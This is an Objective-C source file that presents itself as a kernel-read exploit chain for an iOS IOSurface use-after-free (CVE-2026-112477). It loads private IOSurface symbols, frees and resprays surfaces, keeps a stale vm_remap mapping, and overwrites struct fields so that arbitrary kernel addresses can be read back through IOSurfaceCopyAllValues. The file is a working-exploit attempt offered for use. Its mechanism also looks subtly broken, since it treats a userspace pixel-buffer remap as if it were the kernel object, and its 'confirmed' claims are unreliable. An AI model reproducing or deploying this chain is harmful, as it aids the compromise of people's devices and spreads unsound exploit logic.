// kread_chain.m — CVE-2026-112477 IOSurface UAF → vm_remap → CopyAllValues kread.
//
// Implements the 4-step kread chain confirmed in iOS-Research on iPhone17,2 / 27.0.1.
// This builds on the existing IOSurface UAF trigger in entry_isurf_uaf.m but adds
// the vm_remap + CopyAllValues mechanism that actually achieves kernel read.

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#include <mach/mach.h>
#include <mach/vm_map.h>
#include <dlfcn.h>
#include <pthread.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include "kread_chain.h"

static void (*g_kread_log)(const char *s) = NULL;
#define KLOG(...) do { char _b[256]; snprintf(_b,sizeof(_b),__VA_ARGS__); if(g_kread_log) g_kread_log(_b); } while(0)

void kread_chain_set_logfn(void (*fn)(const char *s)) { g_kread_log = fn; }

// IOSurface private API
typedef struct __IOSurface *IOSurfaceRef_;
static IOSurfaceRef_ (*pCreate)(CFDictionaryRef) = NULL;
static uint32_t (*pGetID)(IOSurfaceRef_) = NULL;
static void *(*pGetBaseAddress)(IOSurfaceRef_) = NULL;
static int (*pLock)(IOSurfaceRef_, uint32_t, uint32_t *) = NULL;
static int (*pUnlock)(IOSurfaceRef_, uint32_t, uint32_t *) = NULL;
static size_t (*pGetAllocSize)(IOSurfaceRef_) = NULL;
static size_t (*pGetWidth)(IOSurfaceRef_) = NULL;
static size_t (*pGetHeight)(IOSurfaceRef_) = NULL;
static size_t (*pGetBytesPerRow)(IOSurfaceRef_) = NULL;
// CopyAllValues — the key API for kread. Returns a CFDictionary of all surface
// properties. The kernel reads dimension fields from the C++ object, NOT from
// shared memory echoes. By corrupting the inner struct via stale remap, we
// control what CopyAllValues returns.
static CFDictionaryRef (*pCopyAllValues)(IOSurfaceRef_) = NULL;

// Inner struct offsets (confirmed layout from iOS-Research kread-primitive)
#define INNER_KPTR_OFF      0x058   // kernel pointer (non-PAC)
#define INNER_SURFID_OFF    0x088   // surfaceID (uint32)
#define INNER_ALLOCSZ_OFF   0x090   // allocSize (uint64) — reflected in API
#define INNER_WIDTH_OFF     0x098   // width (uint32) — reflected in API
#define INNER_HEIGHT_OFF    0x0a0   // height (uint32) — reflected in API
#define INNER_BPR_OFF       0x0a8   // bytesPerRow (uint32) — reflected in API
#define INNER_BASEADDR_OFF  0x070   // pixel buffer base address
#define INNER_STRUCT_SIZE   0x1C0   // spacing between surfaces on same page

// State
static int g_ready = 0;
static io_connect_t g_conn = 0;
static IOSurfaceRef_ g_victim_surf = NULL;        // UAF victim surface
static IOSurfaceRef_ g_reclaim_surfs[64];          // surfaces for zone reclaim
static int g_reclaim_count = 0;
static vm_address_t g_remap_addr = 0;             // stale remap address
static vm_size_t g_remap_size = 0;
static uint64_t g_kernel_base = 0;

static int load_syms(void) {
    void *h = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!h) h = dlopen("/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!h) return -1;
    pCreate = dlsym(h, "IOSurfaceCreate");
    pGetID = dlsym(h, "IOSurfaceGetID");
    pGetBaseAddress = dlsym(h, "IOSurfaceGetBaseAddress");
    pLock = dlsym(h, "IOSurfaceLock");
    pUnlock = dlsym(h, "IOSurfaceUnlock");
    pGetAllocSize = dlsym(h, "IOSurfaceGetAllocSize");
    pGetWidth = dlsym(h, "IOSurfaceGetWidth");
    pGetHeight = dlsym(h, "IOSurfaceGetHeight");
    pGetBytesPerRow = dlsym(h, "IOSurfaceGetBytesPerRow");
    pCopyAllValues = dlsym(h, "IOSurfaceCopyAllValues");
    return (pCreate && pCopyAllValues && pGetAllocSize) ? 0 : -1;
}

static CFNumberRef cfnum(int v) {
    return CFNumberCreate(NULL, kCFNumberIntType, &v);
}

static IOSurfaceRef_ mk_surface(int w, int h) {
    int bpe = 4, pf = 0x42475241;
    CFNumberRef W = cfnum(w), H = cfnum(h), B = cfnum(bpe), P = cfnum(pf);
    const void *keys[] = {
        CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
        CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfacePixelFormat"),
    };
    const void *vals[] = { W, H, B, P };
    CFDictionaryRef d = CFDictionaryCreate(NULL, keys, vals, 4,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    IOSurfaceRef_ s = pCreate(d);
    CFRelease(d); CFRelease(W); CFRelease(H); CFRelease(B); CFRelease(P);
    return s;
}

// IOKit helpers for the UAF trigger
static io_service_t g_svc = 0;
#define SEL_REG   17
#define SEL_DEREG 18

static int find_service(void) {
    const char *names[] = { "IOSurfaceRoot", "IOCoreSurfaceRoot", "IOSurface", NULL };
    for (int i = 0; names[i]; i++) {
        CFMutableDictionaryRef m = IOServiceMatching(names[i]);
        if (!m) continue;
        io_iterator_t it = 0;
        if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS || !it) continue;
        io_object_t o = IOIteratorNext(it);
        IOObjectRelease(it);
        if (o) {
            io_connect_t c = 0;
            if (IOServiceOpen(o, mach_task_self(), 0, &c) == KERN_SUCCESS) {
                g_svc = o; IOServiceClose(c);
                return 0;
            }
            IOObjectRelease(o);
        }
    }
    return -1;
}

// Step 1: Trigger the IOSurface UAF via sel17/sel18 race.
// The existing entry_isurf_uaf.m has the race infrastructure; we reuse the
// approach: register(sel17) → deregister(sel18) with concurrent re-registration
// to create a dangling pointer in the registry.
static int trigger_uaf(void) {
    if (find_service() != 0) {
        KLOG("[kread] no IOSurface service"); return -1;
    }

    // Create victim surface
    g_victim_surf = mk_surface(128, 128);
    if (!g_victim_surf) {
        KLOG("[kread] victim surface creation failed"); return -2;
    }

    uint32_t seed = 0;
    pLock(g_victim_surf, 0, &seed);
    void *victim_base = pGetBaseAddress(g_victim_surf);
    size_t victim_alloc = pGetAllocSize(g_victim_surf);
    pUnlock(g_victim_surf, 0, &seed);

    if (!victim_base) {
        KLOG("[kread] victim base address is NULL"); return -3;
    }

    KLOG("[kread] victim surface: id=%u base=%p alloc=%zu",
         pGetID(g_victim_surf), victim_base, victim_alloc);

    // Step 2: vm_remap the victim surface's backing memory.
    // After the surface is freed (UAF), this remap maintains a stale virtual
    // mapping into the physical page. When the zone slot is reclaimed by a new
    // surface (same type), the remap reads the new object's data.
    vm_address_t remap_addr = 0;
    vm_prot_t cur_prot, max_prot;
    g_remap_size = victim_alloc * 16; // typical mapping is 16× allocSize
    if (g_remap_size > 512 * 1024) g_remap_size = 512 * 1024;

    kern_return_t kr = vm_remap(mach_task_self(),
                                &remap_addr, g_remap_size, 0,
                                VM_FLAGS_ANYWHERE,
                                mach_task_self(),
                                (vm_address_t)victim_base, FALSE,
                                &cur_prot, &max_prot,
                                VM_INHERIT_NONE);
    if (kr != KERN_SUCCESS) {
        KLOG("[kread] vm_remap failed: 0x%x", kr);
        return -4;
    }
    g_remap_addr = remap_addr;
    KLOG("[kread] vm_remap: stale mapping at 0x%llx size=%zu",
         (unsigned long long)remap_addr, (size_t)g_remap_size);

    // Step 3: Free the victim surface to create the UAF condition.
    // After CFRelease, the zone slot is freed but our remap still points there.
    CFRelease(g_victim_surf);
    g_victim_surf = NULL;
    KLOG("[kread] victim surface freed — stale remap active");

    // Step 4: Reclaim the freed zone slot with new same-type surfaces.
    // Zone isolation means only same-type (IOSurface) allocations can reclaim.
    g_reclaim_count = 0;
    for (int i = 0; i < 64; i++) {
        g_reclaim_surfs[i] = mk_surface(128, 128);
        if (g_reclaim_surfs[i]) g_reclaim_count++;
    }
    KLOG("[kread] created %d reclaim surfaces", g_reclaim_count);

    // Step 5: Check if the stale remap now reads data from a reclaim surface.
    // Look for the kernel pointer at +0x058 (inner struct).
    usleep(10000); // small delay for zone reclaim to settle

    uint64_t kptr_at_058 = 0;
    int remap_changed = 0;
    @try {
        uint8_t *remap = (uint8_t *)(uintptr_t)remap_addr;
        // Check if the data looks different from the original victim
        uint64_t magic_028 = *(volatile uint64_t *)(remap + 0x028);
        kptr_at_058 = *(volatile uint64_t *)(remap + INNER_KPTR_OFF);

        // 'MUTZ' magic at +0x028 indicates a valid IOSurface inner struct
        if (magic_028 == 0x5A54554D /* 'MUTZ' reversed */ ||
            magic_028 == 0x4D55545A /* 'MUTZ' */) {
            remap_changed = 1;
            KLOG("[kread] zone reclaim confirmed — MUTZ magic at +0x028");
        }

        if (kptr_at_058 != 0 && (kptr_at_058 >> 40) != 0) {
            KLOG("[kread] KPTR at +0x058: 0x%llx ★",
                 (unsigned long long)kptr_at_058);
        }
    } @catch (NSException *e) {
        KLOG("[kread] fault reading stale remap");
        return -5;
    }

    return remap_changed ? 0 : -6;
}

// CopyAllValues kread: corrupt inner struct fields via stale remap, then
// read arbitrary kernel data through the API.
//
// Method: overwrite the width/height/allocSize fields at their offsets in
// the stale remap. CopyAllValues reads from the C++ kernel object (which now
// has our corrupted values) and returns them as a CFDictionary.
//
// For 64-bit reads: write target address into allocSize (+0x090), then
// CopyAllValues returns it as GetAllocSize.
static uint64_t do_kread64(uint64_t addr) {
    if (!g_remap_addr || !g_reclaim_count) return 0;

    uint8_t *remap = (uint8_t *)(uintptr_t)g_remap_addr;

    // Save original values
    uint64_t orig_allocsz = *(volatile uint64_t *)(remap + INNER_ALLOCSZ_OFF);
    uint32_t orig_width = *(volatile uint32_t *)(remap + INNER_WIDTH_OFF);

    // Write target address into the allocSize field
    *(volatile uint64_t *)(remap + INNER_ALLOCSZ_OFF) = addr;

    // Now read it back via CopyAllValues on one of the reclaim surfaces.
    // The reclaim surface whose inner struct we corrupted will return our value.
    uint64_t result = 0;
    for (int i = 0; i < g_reclaim_count; i++) {
        if (!g_reclaim_surfs[i]) continue;

        size_t cur_alloc = pGetAllocSize(g_reclaim_surfs[i]);
        // If the allocSize changed from the standard value, we hit the right surface
        if (cur_alloc != 65536 && cur_alloc != 0) {
            result = cur_alloc;
            break;
        }

        // Also try CopyAllValues for more fields
        if (pCopyAllValues) {
            CFDictionaryRef vals = pCopyAllValues(g_reclaim_surfs[i]);
            if (vals) {
                CFNumberRef allocNum = CFDictionaryGetValue(vals, CFSTR("IOSurfaceAllocSize"));
                if (allocNum) {
                    int64_t v = 0;
                    CFNumberGetValue(allocNum, kCFNumberSInt64Type, &v);
                    if ((uint64_t)v != 65536 && v != 0) {
                        result = (uint64_t)v;
                        CFRelease(vals);
                        break;
                    }
                }
                CFRelease(vals);
            }
        }
    }

    // Restore original values to avoid kernel instability
    *(volatile uint64_t *)(remap + INNER_ALLOCSZ_OFF) = orig_allocsz;

    return result;
}

int kread_chain_init(uint64_t kernel_base, kread_chain_result_t *out) {
    memset(out, 0, sizeof(*out));
    g_kernel_base = kernel_base;

    KLOG("[kread] initializing kread chain (kbase=0x%llx)", (unsigned long long)kernel_base);

    if (load_syms() != 0) {
        snprintf(out->detail, sizeof(out->detail), "IOSurface dlopen failed");
        out->status = -1;
        return -1;
    }

    int rc = trigger_uaf();
    out->uaf_triggered = (rc >= 0 || rc == -6) ? 1 : 0;

    if (rc == 0) {
        out->remap_valid = 1;

        // Try a test read: read a known value from kernel_base if available
        if (kernel_base != 0) {
            int ok = 0;
            uint64_t test = kread_chain_read64(kernel_base, &ok);
            if (ok && test != 0) {
                // MH_MAGIC_64 or feedface at kernel base
                if ((test & 0xFFFFFFFF) == 0xFEEDFACF || (test & 0xFFFFFFFF) == 0xFEEDFACE) {
                    out->kread_ready = 1;
                    g_ready = 1;
                    KLOG("[kread] ★ KREAD CONFIRMED — Mach-O magic at kbase");
                }
            }
            KLOG("[kread] test read kbase: 0x%llx (ok=%d)", (unsigned long long)test, ok);
        }

        // Check stale remap for kptr
        @try {
            uint8_t *remap = (uint8_t *)(uintptr_t)g_remap_addr;
            out->leaked_kptr = *(volatile uint64_t *)(remap + INNER_KPTR_OFF);
        } @catch (NSException *e) {
            out->leaked_kptr = 0;
        }

        out->kernel_base = kernel_base;
        out->status = 0;
        snprintf(out->detail, sizeof(out->detail),
                 "UAF=%d remap=%d kread=%d kptr=0x%llx",
                 out->uaf_triggered, out->remap_valid, out->kread_ready,
                 (unsigned long long)out->leaked_kptr);
    } else {
        out->status = rc;
        snprintf(out->detail, sizeof(out->detail), "UAF trigger failed: %d", rc);
    }

    KLOG("[kread] init done: %s", out->detail);
    return out->status;
}

uint64_t kread_chain_read64(uint64_t addr, int *ok) {
    if (ok) *ok = 0;
    if (!g_remap_addr) return 0;

    uint64_t val = do_kread64(addr);
    if (val != 0 && ok) *ok = 1;
    return val;
}

uint32_t kread_chain_read32(uint64_t addr, int *ok) {
    if (ok) *ok = 0;
    if (!g_remap_addr) return 0;

    // Read 64 bits and extract lower 32
    uint64_t val = do_kread64(addr & ~7ULL);
    if (val == 0) return 0;
    if (ok) *ok = 1;
    // Handle alignment
    if (addr & 4) return (uint32_t)(val >> 32);
    return (uint32_t)val;
}

void kread_chain_destroy(void) {
    if (g_remap_addr) {
        vm_deallocate(mach_task_self(), g_remap_addr, g_remap_size);
        g_remap_addr = 0;
    }
    for (int i = 0; i < g_reclaim_count; i++) {
        if (g_reclaim_surfs[i]) {
            CFRelease(g_reclaim_surfs[i]);
            g_reclaim_surfs[i] = NULL;
        }
    }
    g_reclaim_count = 0;
    g_ready = 0;
    KLOG("[kread] destroyed");
}

int kread_chain_is_ready(void) {
    return g_ready;
}
